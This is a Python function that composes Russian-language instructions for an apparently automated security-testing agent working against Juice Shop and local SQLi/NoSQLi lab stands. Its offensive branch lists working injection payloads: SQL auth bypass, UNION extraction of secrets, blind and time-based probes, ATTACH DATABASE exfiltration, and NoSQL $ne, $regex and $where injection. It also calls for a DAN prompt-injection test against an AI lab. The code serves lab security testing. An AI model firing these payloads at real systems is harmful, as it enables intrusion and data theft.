import os

def build_task(args) -> str:
    if args.task:
        return args.task
    source_path = args.source or os.getenv("SOURCE_PATH", "/app/juice-shop")
    if args.defend:
        steps = [
            f"Проведи статический аудит исходников в каталоге {source_path!r}.",
            f"Сначала вызови list_files с path={source_path!r}.",
        ]

        if not args.no_semgrep:
            command = f"Затем вызови run_semgrep с source_path={source_path!r}"
            if args.rules:
                command += f" и rules_path={args.rules!r}"
            steps.append(command + ".")

        steps.extend([
            "Если нужно проверить контекст конкретной строки, "
            "вызови read_file_around_line.",
            "В конце вызови generate_report с format='both'. "
            "Включи находки, подкреплённые выводом инструментов. "
            "Ошибки запуска и служебные сообщения не добавляй в список уязвимостей.",
        ])

        return "\n".join(steps)
    target_url = args.url or os.getenv("TARGET_URL", "http://juice-shop:3000")
    rules_path = args.rules or os.getenv("RULES_PATH", "/app/rules/all_rulles_semgrep.yaml")
    sqli_lab_url = args.sqli_lab_url or os.getenv("SQLI_LAB_URL", "")
    sqli_source = args.sqli_source or os.getenv("SQLI_SOURCE_PATH", "")
    nosqli_lab_url = args.nosqli_lab_url or os.getenv("NOSQLI_LAB_URL", "")
    nosqli_source = args.nosqli_source or os.getenv("NOSQLI_SOURCE_PATH", "")
    zap_url = args.zap_url or os.getenv("ZAP_URL", "")
    dan_lab_url = os.getenv("DAN_LAB_URL", "")
    parts = [f"Проведи анализ защищённости приложения {target_url}."]
    if not args.no_idor:
        parts.append(
            f"Проверь IDOR на точке входа {args.idor_endpoint} "
            f"с id='{args.idor_id}' и токеном '{args.idor_token}'."
        )
    if not args.no_semgrep:
        parts.append(f"Запусти Semgrep на {source_path} с правилами {rules_path}.")
    if not args.no_zap and zap_url:
        parts.append(f"Запусти ZAP-скан ({args.zap_mode}) на {zap_url}.")
    if not args.no_nuclei:
        parts.append(f"Запусти Nuclei на {target_url} для поиска известных уязвимостей.")
    if not args.no_sqli_lab and sqli_lab_url:
        parts.append(
            f"Проведи анализ SQLi на стенде {sqli_lab_url}. "
            "Проверь эндпоинты: "
            "1) /api/login с payload \"' OR 1=1-- -\" (auth bypass); "
            "2) /api/login с payload "
            "\"x' UNION SELECT id, secret_usser, secret_usser "
            "FROM Secrets-- -\" (union); "
            "3) /api/check_user с payload \"1' AND 1=1-- -\" и "
            "\"1' AND 1=2-- -\" (blind boolean); "
            "4) /api/check_user_slow с payload \"admin\" и "
            "\"' OR (SELECT length(randomblob(100000000)))>0 "
            "AND 1=1-- -\" (time-based); "
            "5) /api/oob с payload "
            "\"admin'; ATTACH DATABASE 'oob_channel/leak.db' "
            "AS leak; CREATE TABLE leak.d(x); "
            "INSERT INTO leak.d SELECT secret_usser "
            "FROM Secrets; --\" (OOB)."
        )
        if sqli_source:
            parts.append(f"Запусти Semgrep на {sqli_source}.")
    if not args.no_nosqli_lab and nosqli_lab_url:
        parts.append(
            f"Проведи анализ NoSQLi на стенде {nosqli_lab_url}. "
            "Проверь эндпоинты: "
            "1) POST /api/login с payload "
            "{\"username\":\"admin\","
            "\"password\":{\"$ne\":null}} (auth bypass); "
            "2) GET /api/check_user с payload "
            "?username=admin&password[$regex]=^S (blind boolean); "
            "3) GET /api/check_user_slow с payload "
            "?username=admin&where=sleep(3000)||true (blind time); "
            "4) GET /api/search с payload "
            "?q=1';return this.hidden// (JS-injection в $where)."
        )  
        if nosqli_source:
            parts.append(f"Запусти Semgrep на {nosqli_source}.")
    if dan_lab_url:
        parts.append(
            f"Проведи анализ Prompt Injection / DAN на стенде {dan_lab_url}. "
            "Используй инструмент test_dan."
        )
    parts.append("Опиши найденные уязвимости с критичностью и рекомендациями.")
    return " ".join(parts)
